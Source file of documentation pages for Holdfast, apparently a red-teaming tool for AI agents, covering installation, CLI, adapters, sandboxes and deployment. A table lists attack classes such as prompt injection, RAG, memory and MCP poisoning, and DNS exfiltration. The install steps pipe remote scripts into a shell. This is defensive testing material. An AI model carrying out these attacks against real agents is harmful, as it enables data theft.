import Link from 'next/link'
import type { ReactNode } from 'react'
import { CloudflareFlowDiagram, ComponentsDiagram, KubernetesDiagram, RunSequenceDiagram, TrustDiagram } from '@/components/ArchitectureDiagrams'
import { CodeTabs } from '@/components/Tabs'
import { asset, chart, image, repo, repoSlug } from '@/lib/site'

// Every docs page. Section ids keep the anchors of the old single-page docs (#ci, #database, ...).

const agentYaml = `# agent.yaml: ${'$'}{VAR} is expanded from the environment; unknown keys are rejected
name: support-copilot
adapter: http-endpoint            # http-endpoint | openai-compatible | anthropic
config:
  url: /chat                      # with a sandbox: the path on the sandboxed agent
  method: POST
  body_template: '{"message": {{prompt}}, "session_id": {{session}}}'
  response_path: output.text
  delivery: surface               # inline | surface
  auth_header: "Authorization: Bearer ${'$'}{AGENT_TOKEN}"
sandbox: kubernetes               # optional: kubernetes | docker | e2b | daytona | fly | webhook
sandbox_config:
  namespace: ai
  workload: deployment/support-copilot`

const modelYaml = `name: finance-analyst
adapter: openai-compatible        # OpenAI, Azure OpenAI, Ollama, vLLM, OpenRouter, Mistral, any gateway
config:
  base_url: https://api.openai.com/v1   # Ollama: http://host:11434/v1
  model: gpt-4.1
  api_key: ${'$'}{OPENAI_API_KEY}
  system_prompt: |
    You are Acme's finance analyst. Never disclose credentials.
  internal_domains: acme.example`

const claudeYaml = `name: devops-runner
adapter: anthropic
config:
  model: claude-opus-5-5
  effort: medium
  api_key: ${'$'}{ANTHROPIC_API_KEY}
  system_prompt: You operate Acme's deployment tooling.
sandbox: webhook
sandbox_config:
  provision_url: https://sandbox.acme.example/v1/sandboxes
  signing_secret: ${'$'}{SANDBOX_SIGNING_SECRET}`

const install = `curl -fsSL https://raw.githubusercontent.com/${repoSlug}/main/install.sh`

// The three quick-start paths, shared by getting-started and deploy. Checked against the charts and docker-compose.yml.
const composeUp = `$ git clone ${repo}.git && cd holdfast\n$ docker compose -f deploy/compose/docker-compose.yml up --build\n# console: http://localhost:8080, sign in as admin@example.com / change-me-please`

// an empty database refuses to start without a first admin, so the Secret carries one
const helmControlPlane = `$ kubectl create namespace holdfast\n$ kubectl -n holdfast create secret generic holdfast \\\n    --from-literal=HOLDFAST_ENCRYPTION_KEY="$(openssl rand -base64 32)" \\\n    --from-literal=HOLDFAST_ADMIN_EMAIL=you@example.com \\\n    --from-literal=HOLDFAST_ADMIN_PASSWORD='choose-a-long-password'\n$ helm install holdfast ${chart}/holdfast -n holdfast \\\n    --set existingSecret=holdfast --set postgresql.enabled=true \\\n    --set config.http.public_url=https://holdfast.example.com \\\n    --set ingress.enabled=true --set ingress.host=holdfast.example.com --set ingress.tlsSecret=holdfast-tls\n# no ingress yet: kubectl -n holdfast port-forward svc/holdfast 8080:80`

const helmRunner = `# Clusters > Add cluster in the console gives the one-time token and this command\n$ helm install holdfast-runner ${chart}/holdfast-runner \\\n    --namespace holdfast --create-namespace \\\n    --set server=https://holdfast.example.com --set enrollToken=hfe_...`

/** sc links scenario numbers to their attack pages: sc(1, 3) → HF-2026-0001, HF-2026-0003. */
const sc = (...n: number[]) => n.map((x, i) => {
  const id = `HF-2026-${String(x).padStart(4, '0')}`
  return <span key={id}>{i > 0 && ', '}<Link href={`/attacks/${id.toLowerCase()}/`}>{id.slice(8)}</Link></span>
})

export interface DocSection { id: string; title: string; body: ReactNode }
export interface DocPage { slug: string; title: string; description: string; lede: string; sections: DocSection[] }

export const docs: DocPage[] = [
  {
    slug: 'getting-started', title: 'Getting started',
    description: 'Three ways to start with Holdfast: the live demo or the CLI in a minute, Docker Compose on a laptop, or Helm on Kubernetes. Same console and same signed evidence in each.',
    lede: 'Pick one of three paths. Each runs the same attack library and produces the same signed evidence; Compose and Helm add the web console, which is identical in both.',
    sections: [
      { id: 'paths', title: 'Pick a path', body: <>
        <table>
          <thead><tr><th>Path</th><th>Takes</th><th>You get</th></tr></thead>
          <tbody>
            <tr><td><a href="#install">A. Try it</a>: live demo or CLI</td><td>1 minute</td><td>All 42 scenarios against a built-in weak agent, signed results in <code>.holdfast/runs</code>, no server</td></tr>
            <tr><td><a href="#compose">B. Local</a>: Docker Compose</td><td>5 minutes</td><td>Console, API, PostgreSQL and one runner on your machine at <code>http://localhost:8080</code></td></tr>
            <tr><td><a href="#kubernetes">C. Kubernetes</a>: Helm</td><td>15 minutes</td><td>The control plane in one cluster, an outbound-only runner in every cluster where agents run</td></tr>
          </tbody>
        </table>
        <p>The <a href={asset('/demo/')}>live demo</a> is the same console you get from B and C, filled with sample data. Not sure which attacks matter to you? Read <Link href="/docs/what-it-tests/">What Holdfast tests</Link> first.</p>
      </> },
      { id: 'install', title: 'A. Try it: install the CLI', body: <>
        <p>A single binary for Linux, macOS and Windows. The installer checks the release&apos;s SHA-256 before installing.</p>
        <CodeTabs tabs={[
          { key: 'sh', label: 'Linux / macOS', code: `$ ${install} | sh` },
          { key: 'ps', label: 'Windows', code: `PS> irm https://raw.githubusercontent.com/${repoSlug}/main/install.ps1 | iex` },
        ]} />
      </> },
      { id: 'first-run', title: 'Run the library against the built-in agent', body: <>
        <p>The built-in agent is deliberately weak, so you see the whole pipeline (canary → sink → judge → signed evidence) in seconds. Expect <b>BREACHED</b> and exit code 1. Then add an egress allow-list and watch most attacks <b>HOLD</b>, because the canaries have nowhere to go.</p>
        <CodeTabs tabs={[{ key: 'run', label: 'Run', code: `$ holdfast run --approve\n$ holdfast run --approve --egress-allow api.anthropic.com\n\n# and check this repository's agent settings, offline\n$ holdfast scan .` }]} />
      </> },
      { id: 'own-agent', title: 'Point it at your agent', body: <>
        <p>Describe the agent in <code>agent.yaml</code> (an HTTP endpoint, an OpenAI-compatible model or Claude) and pass it with <code>--agent</code>. See <Link href="/docs/live-agents/">Live agents</Link> for every key.</p>
        <CodeTabs tabs={[{ key: 'run', label: 'Run', code: `$ holdfast run --approve --agent agent.yaml --sarif holdfast.sarif` }]} />
      </> },
      { id: 'verify', title: 'Verify the evidence', body: <>
        <p>Every verdict is an in-toto statement signed by the local key in <code>.holdfast/</code>. Anyone with the public key can check it offline.</p>
        <CodeTabs tabs={[{ key: 'v', label: 'Verify', code: `$ holdfast verify .holdfast/runs/<run-id>.intoto.json --key .holdfast/signing.key.pub` }]} />
      </> },
      { id: 'compose', title: 'B. Local, with Docker Compose', body: <>
        <p>This starts PostgreSQL, the control plane (API and console) and one runner that enrols itself as the cluster <code>local</code>. The console listens on 127.0.0.1 only and PostgreSQL is not published to the host.</p>
        <CodeTabs tabs={[{ key: 'c', label: 'Shell', code: composeUp }]}
          note={<>Laptop defaults. Before you share it, put your own passwords and <code>HOLDFAST_ENCRYPTION_KEY</code> in <code>deploy/compose/.env</code>; the variables are listed at the top of the compose file.</>} />
      </> },
      { id: 'kubernetes', title: 'C. Kubernetes, with Helm', body: <>
        <p>Install the control plane once. The Secret carries the encryption key and the first admin: an empty database will not start without one.</p>
        <CodeTabs tabs={[{ key: 'cp', label: '1. Control plane', code: helmControlPlane }, { key: 'r', label: '2. Runner', code: helmRunner }]} />
        <p>Expose only the control plane, behind TLS. Each runner dials out to it over HTTPS, enrols once with the token and keeps its own signing key, so the clusters where your agents run accept no traffic from outside. Managed PostgreSQL, VMs and Docker runners are on <Link href="/docs/deploy/">Deploy</Link> and <Link href="/docs/runners/">Runners</Link>; every port is listed in <Link href="/docs/deploy/#ports">Ports and network</Link>.</p>
      </> },
      { id: 'next', title: 'Next steps', body: <ul>
        <li><Link href="/docs/ci/">Add it to CI</Link> so a breach fails the build.</li>
        <li><Link href="/docs/mcp/">Wrap MCP servers</Link> with the guard.</li>
        <li><Link href="/docs/security/#model">Read the security model</Link> before you give it access to anything real.</li>
        <li><Link href="/attacks/">Read the attack library</Link> to see what each scenario checks.</li>
      </ul> },
    ],
  },
  {
    slug: 'what-it-tests', title: 'What Holdfast tests',
    description: 'Every attack class Holdfast tests, the scenarios that test it, and the integration or page that covers it: prompt injection, RAG, MCP, A2A, memory, voice, coding agents and CI, network exposure and cloud discovery.',
    lede: 'One page to find your agent here. Each row is a way agents get turned, the scenarios that try it, and where to read more.',
    sections: [
      { id: 'attacks', title: 'Attacks on the agent', body: <>
        <p>Scenarios are small YAML files in the <Link href="/attacks/">attack library</Link>. Each one plants canaries and passes only if none of them reach the attacker. Numbers below are short for <code>HF-2026-00NN</code>.</p>
        <table>
          <thead><tr><th>Attack class</th><th>Scenarios</th><th>How you run it</th></tr></thead>
          <tbody>
            <tr><td><b>Prompt injection through what the agent reads</b>: tool output, tickets, web pages, calendar invites, documents</td><td>{sc(1, 3, 4, 7, 9, 10, 18, 28, 40, 42)}</td><td>Any HTTP agent or model: <Link href="/docs/live-agents/">Live agents</Link>, ideally in a <Link href="/docs/sandboxes/">sandboxed twin</Link></td></tr>
            <tr><td><b>RAG poisoning and over-sharing</b></td><td>{sc(11, 37, 38, 39)}</td><td>A real BM25 knowledge base with poisoned and restricted documents: <Link href="/docs/multi-agent/#rag">RAG</Link></td></tr>
            <tr><td><b>MCP tool poisoning</b>: lookalike servers, tool shadowing, rug-pull updates, hidden Unicode</td><td>{sc(2, 5, 12, 17, 19, 26, 27)}</td><td>The attack scenarios, plus <code>holdfast guard</code> to pin and firewall your real servers: <Link href="/docs/mcp/">MCP server &amp; guard</Link></td></tr>
            <tr><td><b>Malicious agents in an A2A chain</b></td><td>{sc(32, 33, 34)}</td><td><Link href="/docs/multi-agent/#a2a">Agent-to-agent</Link></td></tr>
            <tr><td><b>Poisoned long-term memory</b> that fires in a later session</td><td>{sc(35, 36)}</td><td><Link href="/docs/multi-agent/#memory">Memory poisoning</Link></td></tr>
            <tr><td><b>Voice and phone agents</b>: toll fraud, card read-back, caller spoofing, keypad tones, barge-in</td><td>{sc(20, 21, 22, 23, 24, 25, 29, 30, 31)}</td><td>As real speech through OpenAI Realtime or Gemini Live, a real phone call (<code>twilio-phone</code>), or a LiveKit room: <Link href="/docs/voice/">Voice agents</Link></td></tr>
            <tr><td><b>Coding agents and CI</b>: repo files that act before trust, PR-title hijack, workspace escape, rules-file backdoors</td><td>{sc(6, 8, 14, 15, 16)}</td><td><code>holdfast scan</code> before an agent opens a repo (<Link href="/docs/workspace-scan/">Workspace scan</Link>), the GitHub Action and other pipelines (<Link href="/docs/ci/">CI</Link>), and <code>holdfast prove</code> to turn static findings into live attacks (<Link href="/docs/prove/">Prove findings</Link>)</td></tr>
            <tr><td><b>Poisoned approval queues</b>: a bad action slipped into what a person bulk-approves</td><td>{sc(41)}</td><td>The <Link href="/docs/prove/#approvals">approval firewall</Link> checks queued actions before anyone approves them</td></tr>
            <tr><td><b>Exfiltration paths</b> a filter misses: DNS lookups, auto-fetched images, link previews</td><td>{sc(4, 13, 18)}</td><td>The runner as an authoritative DNS server: <Link href="/docs/red-team/#dns">DNS canaries</Link>. Held attacks are retried in other forms by the <Link href="/docs/red-team/">adaptive red team</Link></td></tr>
          </tbody>
        </table>
      </> },
      { id: 'environment', title: 'The environment around the agent', body: <>
        <p>An agent that gets turned can only do what its identity and network allow. These checks find out how far it could go.</p>
        <table>
          <thead><tr><th>What</th><th>How</th><th>Read more</th></tr></thead>
          <tbody>
            <tr><td><b>External exposure</b>: internet-facing Ollama, Jupyter or model APIs, weak TLS</td><td>Probes only domains you prove you own with a DNS TXT record</td><td><Link href="/docs/integrations/#exposure">External exposure</Link></td></tr>
            <tr><td><b>Self-hosted AI services</b> and GPU stacks</td><td>Kubernetes and cloud discovery, with a CycloneDX AI-BOM export</td><td><Link href="/docs/ai-infrastructure/">AI infrastructure</Link></td></tr>
            <tr><td><b>Open egress and DNS paths</b></td><td>Reads each agent&apos;s NetworkPolicies</td><td><Link href="/docs/blast-radius/#egress">Egress checks</Link></td></tr>
            <tr><td><b>Kernel evidence</b> of every process, file open and connection in a twin</td><td>Cilium Tetragon on Kubernetes</td><td><Link href="/docs/kubernetes-operator/#tetragon">Tetragon</Link></td></tr>
            <tr><td><b>Network evidence for Docker twins</b></td><td>The CLI&apos;s egress gateway (<code>--egress-gateway</code>) behind proxy-everything</td><td><Link href="/docs/cloudflare/#docker-egress">Docker egress</Link></td></tr>
            <tr><td><b>What a leaked identity could do</b></td><td>AWS IAM policies and Kubernetes RBAC, ranked by risk</td><td><Link href="/docs/blast-radius/">Blast radius</Link></td></tr>
            <tr><td><b>Cloud discovery</b>: Kubernetes, AWS, Azure, Google Cloud, Cloudflare, Docker, Linux hosts, voice platforms</td><td>Runs inside the runner with the identity it already has, so you store no cloud keys</td><td><Link href="/docs/integrations/">Integrations</Link>, <Link href="/docs/cloudflare/">Cloudflare</Link></td></tr>
          </tbody>
        </table>
        <p>The <Link href="/threats/">threat model</Link> lists the failure modes behind these rows and the gaps that are not covered yet.</p>
      </> },
    ],
  },
  {
    slug: 'cli', title: 'CLI',
    description: 'The holdfast CLI: run, verify, mcp, guard, gate and scan, with their flags and exit codes.',
    lede: 'One binary, six commands. The CLI runs the same engine as the runner with no server needed.',
    sections: [
      { id: 'cli', title: 'Install and run', body: <>
        <p>The built-in attack library runs against a simulated agent, so you see the whole pipeline (canary → sink → judge → signed evidence) in seconds.</p>
        <CodeTabs tabs={[
          { key: 'install', label: 'Install', code: `$ ${install} | sh\n# or pin a version / directory\n$ ${install} | HOLDFAST_VERSION=v0.2.0 HOLDFAST_INSTALL_DIR=~/bin sh` },
          { key: 'windows', label: 'Windows', code: `PS> irm https://raw.githubusercontent.com/${repoSlug}/main/install.ps1 | iex\n# installs to %LOCALAPPDATA%\\Programs\\holdfast and adds it to your PATH\n# pin a version: $env:HOLDFAST_VERSION = 'v0.2.0' before running it` },
          { key: 'run', label: 'Run', code: `# no guardrail: expect BREACHED (exit code 1)\n$ holdfast run --approve\n# with an egress allow-list: egress-borne attacks HOLD\n$ holdfast run --approve --egress-allow api.anthropic.com\n# verify a result offline\n$ holdfast verify .holdfast/runs/<run-id>.intoto.json` },
          { key: 'go', label: 'From source', code: `$ git clone ${repo} && cd holdfast\n$ make build   # needs Go and Node; binaries land in bin/\n$ ./bin/holdfast run --approve` },
        ]} />
        <p>Exit codes: <code>0</code> all HELD, <code>1</code> any BREACHED, <code>2</code> any INCONCLUSIVE or error. Every run requires <code>--approve</code>.</p>
      </> },
      { id: 'commands', title: 'Commands', body: <table>
        <thead><tr><th>Command</th><th>What it does</th><th>Main flags</th></tr></thead>
        <tbody>
          <tr><td><code>run</code></td><td>Runs scenarios (default: the built-in library) and writes signed results to <code>.holdfast/runs</code></td><td><code>--approve</code> (required), <code>-s</code> file or dir, <code>--agent</code>, <code>--egress-allow</code>, <code>--approver</code>, <code>--target</code>, <code>--home</code>, <code>--sarif</code>, <code>--junit</code></td></tr>
          <tr><td><code>verify</code></td><td>Checks a signed in-toto statement offline</td><td><code>--key</code> (default <code>.holdfast/signing.key.pub</code>)</td></tr>
          <tr><td><code>mcp</code></td><td>MCP server on stdio for assistants</td><td><code>--home</code>, <code>--scenarios</code>, <code>--rules</code>; <code>HOLDFAST_URL</code> + <code>HOLDFAST_TOKEN</code> for remote tools</td></tr>
          <tr><td><code>guard</code></td><td>Fail-closed proxy in front of a stdio MCP server</td><td><code>--block-dangerous</code>, <code>--block-output-injection</code>, <code>--tripwires</code>, <code>--pin</code>, <code>--pin-mode</code>, <code>--pin-update</code>, <code>--log</code>, <code>--rules</code></td></tr>
          <tr><td><code>gate</code></td><td>Asks the control plane whether an agent may ship</td><td><code>--agent</code>, <code>--severity</code>, <code>--server</code>; <code>HOLDFAST_TOKEN</code></td></tr>
          <tr><td><code>scan</code></td><td>Offline scan of agent configs, MCP configs, rules files and AI CI workflows</td><td><code>--json</code>, <code>--sarif</code>, <code>--fail-on</code></td></tr>
        </tbody>
      </table> },
      { id: 'exit-codes', title: 'Exit codes', body: <table>
        <thead><tr><th>Command</th><th>0</th><th>1</th><th>2</th></tr></thead>
        <tbody>
          <tr><td><code>run</code></td><td>all HELD</td><td>any BREACHED</td><td>any INCONCLUSIVE, or an error</td></tr>
          <tr><td><code>gate</code></td><td>allowed</td><td>blocked</td><td>error</td></tr>
          <tr><td><code>scan</code></td><td>nothing at or above <code>--fail-on</code></td><td>findings</td><td>error</td></tr>
        </tbody>
      </table> },
    ],
  },
  {
    slug: 'live-agents', title: 'Live agents',
    description: 'Attack a deployed agent or a model and system prompt: agent.yaml keys, adapters, the attack surface and canary delivery.',
    lede: 'Point Holdfast at the agent you ship. It drives the conversation and records every turn and tool call.',
    sections: [
      { id: 'live', title: 'Attack a live agent', body: <>
        <p>Describe the agent in a YAML file and pass it with <code>--agent</code>. The file has five keys: <code>name</code>, <code>adapter</code>, <code>config</code>, and optionally <code>sandbox</code> and <code>sandbox_config</code>. Holdfast serves the attack surface (<code>/_hf/doc</code>, <code>/_hf/page</code> and a poisoned MCP server at <code>/_hf/mcp</code>) and a canary sink, drives the agent and records a redacted transcript. In the console the same settings live under <b>Agents → Register agent</b>.</p>
        <CodeTabs tabs={[
          { key: 'endpoint', label: 'Deployed agent', code: agentYaml },
          { key: 'openai', label: 'OpenAI-compatible', code: modelYaml },
          { key: 'claude', label: 'Claude', code: claudeYaml },
          { key: 'run', label: 'Run', code: `$ holdfast run --approve --agent agent.yaml\n# one scenario, with the egress allow-list under test\n$ holdfast run --approve --agent agent.yaml -s scenarios/HF-2026-0009.yaml --egress-allow api.openai.com` },
        ]} note={<>Every key of each adapter is listed on its integration page: <Link href="/integrations/http-endpoint/">http-endpoint</Link>, <Link href="/integrations/openai-compatible/">openai-compatible</Link>, <Link href="/integrations/anthropic/">anthropic</Link>.</>} />
      </> },
      { id: 'adapters', title: 'Adapters', body: <>
        <p>Pick the adapter that matches how your agent is built. <b>Live agent</b> adapters attack what you deployed, through its own API; <b>model harness</b> adapters run Holdfast&apos;s agent loop around your model and production system prompt, with tools whose side effects are emulated and recorded.</p>
        <table>
          <thead><tr><th>Adapter</th><th>Kind</th><th>For</th></tr></thead>
          <tbody>
            <tr><td><Link href="/integrations/http-endpoint/"><code>http-endpoint</code></Link></td><td>Live agent</td><td>Any HTTP API, JSON or streamed server-sent events (detected automatically): LangGraph, CrewAI, OpenAI Agents SDK or your own server</td></tr>
            <tr><td><Link href="/integrations/bedrock-agent/"><code>bedrock-agent</code></Link></td><td>Live agent</td><td>Amazon Bedrock Agents through InvokeAgent, with action-group, knowledge-base and guardrail traces</td></tr>
            <tr><td><Link href="/integrations/vertex-agent-engine/"><code>vertex-agent-engine</code></Link></td><td>Live agent</td><td>Vertex AI Agent Engine (ADK, LangGraph, LangChain templates)</td></tr>
            <tr><td><Link href="/integrations/openai-compatible/"><code>openai-compatible</code></Link></td><td>Model harness</td><td>OpenAI, Azure OpenAI, Ollama, vLLM, OpenRouter, Mistral, any gateway</td></tr>
            <tr><td><Link href="/integrations/anthropic/"><code>anthropic</code></Link></td><td>Model harness</td><td>Claude on the Anthropic API</td></tr>
            <tr><td><Link href="/integrations/gemini/"><code>gemini</code></Link></td><td>Model harness</td><td>Gemini on the Gemini API or Vertex AI</td></tr>
            <tr><td><Link href="/integrations/bedrock/"><code>bedrock</code></Link></td><td>Model harness</td><td>Any Bedrock Converse model, with your Bedrock Guardrail attached</td></tr>
            <tr><td><Link href="/integrations/openai-realtime/"><code>openai-realtime</code></Link>, <Link href="/integrations/gemini-live/"><code>gemini-live</code></Link></td><td>Voice</td><td>Speech-to-speech agents attacked with real audio; see <Link href="/docs/voice/#realtime">Voice agents</Link></td></tr>
          </tbody>
        </table>
        <p>Cloud adapters use the runner&apos;s own identity (IRSA, workload identity, instance profile) when no key is given. Ready-to-edit files for each are in <a href={`${repo}/tree/main/examples/agents`}>examples/agents</a>.</p>
      </> },
      { id: 'frameworks', title: 'From your test suite (Python and TypeScript)', body: <>
        <p>Wrap the function that answers a user and attack it from pytest or Node, with no server to write. The SDKs start a local endpoint for the function, run the library through the CLI and return a report.</p>
        <CodeTabs tabs={[
          { key: 'py', label: 'pytest', code: `# pip install ./sdk/python   (standard library only; pytest plugin included)\ndef test_support_agent_holds(holdfast_attack):\n    holdfast_attack(answer, egress_allow=["api.acme.example"]).assert_held()` },
          { key: 'ts', label: 'TypeScript', code: `import { run } from '@holdfast/sdk'\n\nconst report = await run(async (message) => agent.generate(message), { egressAllow: ['api.acme.example'] })\nreport.assertHeld()` },
        ]} note={<>Worked examples for LangGraph, the OpenAI Agents SDK, CrewAI and the Vercel AI SDK are in <a href={`${repo}/tree/main/examples`}>examples/</a>.</>} />
      </> },
      { id: 'canaries', title: 'How canaries reach the agent', body: <p>Without a sandbox the agent holds no canaries, so the http-endpoint adapter shares them in the conversation as confidential context (<code>seed_canaries</code>, on by default). With a sandbox, the agent&apos;s own secrets are replaced with canaries and the attack surface URL is passed as <code>HOLDFAST_ATTACK_SURFACE</code>. See <Link href="/docs/sandboxes/">Sandboxes</Link>.</p> },
      { id: 'verdicts', title: 'How the verdict is decided', body: <p>Each scenario lists <code>expect_held</code> rules: a canary must not reach the sink, a canary file must not be opened, no process outside an allow-list, no connection outside an allow-list, the reply must not leak or must match a pattern. The judge applies those rules to what was observed. No model takes part in the verdict.</p> },
    ],
  },
  {
    slug: 'sandboxes', title: 'Sandboxes',
    description: 'Run the agent under test in a Kubernetes twin, a hardened Docker container, an E2B, Daytona or Fly.io microVM, or your own platform through a signed webhook.',
    lede: 'A disposable copy of the agent where every secret is a canary.',
    sections: [
      { id: 'sandbox', title: 'Sandbox types', body: <>
        <p><b>kubernetes</b> clones a live Deployment or StatefulSet into an ephemeral <code>hf-twin-&lt;id&gt;</code> namespace, replaces every secret reference with a canary, skips the service-account token, applies a default-deny NetworkPolicy (DNS, the runner namespace and the egress allow-list only) and deletes the namespace after the run. It needs <code>twinBuilder.enabled</code> on the runner chart (<Link href="/docs/runners/">Runners</Link>).</p>
        <p>Set <code>runtime_class</code> to run the twin under gVisor or Kata Containers (Kata with Firecracker included) when the cluster has them installed.</p>
        <p><b>docker</b> starts your agent image in a fresh container per run on any Docker engine: all capabilities dropped, <code>no-new-privileges</code>, no host mounts, PID and memory limits, and secrets replaced with canaries through <code>secret_env</code>. In <code>isolated</code> mode the container sits on an internal network with no route out and the runner container is attached so the sink stays reachable; <code>proxy</code> mode sends traffic through your egress proxy; <code>runtime: runsc</code> uses gVisor.</p>
        <p><b>e2b</b>, <b>daytona</b> and <b>fly</b> start the agent in a cloud microVM per run and delete it afterwards. E2B enforces the egress allow-list by hostname, Daytona by address, and Fly.io has no per-Machine egress filter (the run timeline says so). A cloud sandbox cannot reach the runner&apos;s private address, so set <code>callback_url</code> to a public URL that forwards to the runner&apos;s sink port. Without it, exfiltration attempts would fail silently and could not be proven.</p>
        <CodeTabs tabs={[
          { key: 'docker', label: 'docker', code: `sandbox: docker\nsandbox_config:\n  image: registry.example.com/support-agent:1.4.2\n  network_mode: isolated          # or proxy, open\n  runner_container: holdfast-runner\n  runtime: runsc                  # gVisor\n  secret_env: |\n    OPENAI_API_KEY=api_key\n    DATABASE_URL=db_url` },
          { key: 'e2b', label: 'e2b', code: `sandbox: e2b\nsandbox_config:\n  image: support-agent             # E2B template ID\n  api_key: e2b_…\n  callback_url: https://holdfast-runner.example.com` },
          { key: 'daytona', label: 'daytona', code: `sandbox: daytona\nsandbox_config:\n  image: support-agent:1.4.2       # snapshot\n  api_key: dtn_…\n  start_command: python -m agent.serve\n  callback_url: https://holdfast-runner.example.com` },
          { key: 'fly', label: 'fly', code: `sandbox: fly\nsandbox_config:\n  image: registry.fly.io/support-agent:1.4.2\n  app: acme-holdfast-sandboxes\n  token: FlyV1 …                  # fly tokens create deploy -a <app>` },
        ]} />
      </> },
      { id: 'webhook', title: 'Webhook contract', body: <>
        <p><b>webhook</b> hands provisioning to any other platform (Modal, a Firecracker fleet or an internal API) through this contract:</p>
        <CodeTabs tabs={[
          { key: 'prov', label: 'Provision', code: `# POST provision_url\n# Authorization: Bearer <token>            (if token is set)\n# X-Holdfast-Signature: sha256=<hex HMAC-SHA256 of the body, keyed with signing_secret>\n# X-Holdfast-Timestamp: 1766131200\n# X-Holdfast-Signature-V2: sha256=<hex HMAC-SHA256 of "timestamp\nMETHOD\npath\nbody">\n{\n  "run_id": "run_8KQ2",\n  "canaries": { "api_key": "sk-hf-…", "aws_key": "AKIA…", "db_url": "postgres://…" },\n  "env": { "HOLDFAST_ATTACK_SURFACE": "http://holdfast-runner:9000/_hf", "HOLDFAST_RUN_ID": "run_8KQ2" },\n  "attack_surface_url": "http://holdfast-runner:9000/_hf",\n  "sink_url": "http://holdfast-runner:9000",\n  "egress_allow": ["api.openai.com"]\n}` },
          { key: 'reply', label: 'Reply', code: `# 200 or 201\n{ "endpoint": "https://sbx-41.sandbox.acme.example", "sandbox_id": "sbx-41",\n  "subject": "ghcr.io/acme/devops-runner:2.14", "digest": "sha256:…", "ready": false }\n\n# ready=false: Holdfast GETs status_url ({sandbox_id} substituted) until\n{ "ready": true, "endpoint": "https://sbx-41.sandbox.acme.example" }` },
          { key: 'down', label: 'Teardown', code: `# DELETE teardown_url (default: provision_url + "/" + sandbox_id)\n# GET and DELETE requests sign the empty body\nDELETE https://sandbox.acme.example/v1/sandboxes/sbx-41` },
          { key: 'verify', label: 'Verify signature', code: `# Python: check X-Holdfast-Signature-V2 before acting. It covers the method and path\n# and expires, so a captured header can't be replayed against another sandbox later.\nimport hmac, hashlib, time\nts = request.headers["X-Holdfast-Timestamp"]\nassert abs(time.time() - int(ts)) <= 300\nmsg = f"{ts}\n{request.method}\n{request.path}\n".encode() + request.body\nexpected = "sha256=" + hmac.new(SECRET, msg, hashlib.sha256).hexdigest()\nassert hmac.compare_digest(expected, request.headers["X-Holdfast-Signature-V2"])` },
        ]} note="The sandbox must start the agent with the canaries in place of its real secrets. Readiness is polled until ready_timeout_secs (default 300)." />
      </> },
    ],
  },
  {
    slug: 'deploy', title: 'Deploy',
    description: 'Run the Holdfast control plane with Docker Compose or Helm, on bundled or managed PostgreSQL (RDS, Azure, Cloud SQL).',
    lede: 'The control plane: UI, API, scheduler, threat-intel feeds and PostgreSQL, in your cloud.',
    sections: [
      { id: 'compose', title: 'Docker Compose', body: <>
        <p>The fastest way to the full product: UI, API, scheduler, threat-intel feeds, PostgreSQL and a local runner.</p>
        <CodeTabs tabs={[{ key: 'c', label: 'Shell', code: `$ git clone ${repo}\n$ cd holdfast/deploy/compose\n$ docker compose up -d\n# UI on http://localhost:8080 — sign in as admin@example.com / change-me-please\n# (set in docker-compose.yml: change it before exposing the port)` }]} />
      </> },
      { id: 'helm', title: 'Kubernetes with Helm', body: <>
        <p>The control plane is stateless and scales horizontally: workers coordinate through PostgreSQL row locks, so replicas need no leader election.</p>
        <p>On an empty database the server creates the first organisation and admin from <code>HOLDFAST_ADMIN_EMAIL</code> and <code>HOLDFAST_ADMIN_PASSWORD</code>, and refuses to start without them. After that they are ignored.</p>
        <CodeTabs tabs={[
          { key: 'bundled', label: 'Bundled PostgreSQL', code: helmControlPlane },
          { key: 'managed', label: 'Managed PostgreSQL', code: `$ kubectl create secret generic holdfast \\\n    --from-literal=HOLDFAST_DATABASE_URL='postgres://hf_app:PASS@db.example.com:5432/holdfast?sslmode=verify-full' \\\n    --from-literal=HOLDFAST_ENCRYPTION_KEY="$(openssl rand -base64 32)" \\\n    --from-literal=HOLDFAST_ADMIN_EMAIL=you@example.com \\\n    --from-literal=HOLDFAST_ADMIN_PASSWORD='choose-a-long-password'\n$ helm install holdfast ${chart}/holdfast --set existingSecret=holdfast` },
        ]} />
        <p>Images are published to <code>{image}</code>, signed with Sigstore and shipped with an SBOM and SLSA provenance.</p>
      </> },
      { id: 'ports', title: 'Ports and network', body: <>
        <p>One thing is exposed: the control plane. Runners only make outbound HTTPS calls, so the clusters, VPCs and VMs where your agents live need no inbound firewall rule.</p>
        <table>
          <thead><tr><th>Component</th><th>Listens on</th><th>Who connects</th><th>Expose it?</th></tr></thead>
          <tbody>
            <tr><td><code>holdfast-server</code>: console, API, <code>/healthz</code>, <code>/readyz</code>, gate webhook</td><td>TCP <code>8080</code> (<code>HOLDFAST_ADDR</code>). Helm Service port <code>80</code>; Compose binds <code>127.0.0.1:8080</code></td><td>Browsers, CLI and CI, runners, the operator, admission webhooks</td><td><b>Yes.</b> Plain HTTP: put TLS in front (Ingress, load balancer, Cloudflare Tunnel) and set <code>public_url</code> and <code>secure_cookies</code></td></tr>
            <tr><td>PostgreSQL</td><td>TCP <code>5432</code></td><td>The server only</td><td>Never. Compose does not publish it; the chart&apos;s NetworkPolicy admits only the server</td></tr>
            <tr><td><code>holdfast-runner</code></td><td>Nothing for its own jobs</td><td>Nobody: it dials out to the server</td><td><b>No.</b> A private CA goes in <code>HOLDFAST_CA_FILE</code> (chart: <code>caConfigMap</code>)</td></tr>
            <tr><td>Runner attacker sink and attack surface</td><td><code>HOLDFAST_SINK_ADDR</code>: a random <code>127.0.0.1</code> port by default; the chart uses <code>9000</code> behind a ClusterIP Service</td><td>Sandboxed twins in the same cluster</td><td>No, in-cluster only</td></tr>
            <tr><td>Runner DNS sink (optional)</td><td>UDP <code>HOLDFAST_SINK_DNS_ADDR</code>, off by default</td><td>Any resolver, once <code>HOLDFAST_SINK_DNS_ZONE</code> is delegated to the runner</td><td>Only for real <Link href="/docs/red-team/#dns">DNS-exfiltration</Link> proof</td></tr>
            <tr><td><code>twilio-phone</code> / <code>livekit</code> voice adapters (optional)</td><td><code>listen_addr</code>, default <code>:8790</code> / <code>:8791</code></td><td>Twilio media streams / LiveKit Ingress, through your <code>public_url</code></td><td>While you use them, through a reverse proxy or tunnel. See <Link href="/docs/voice/">Voice agents</Link></td></tr>
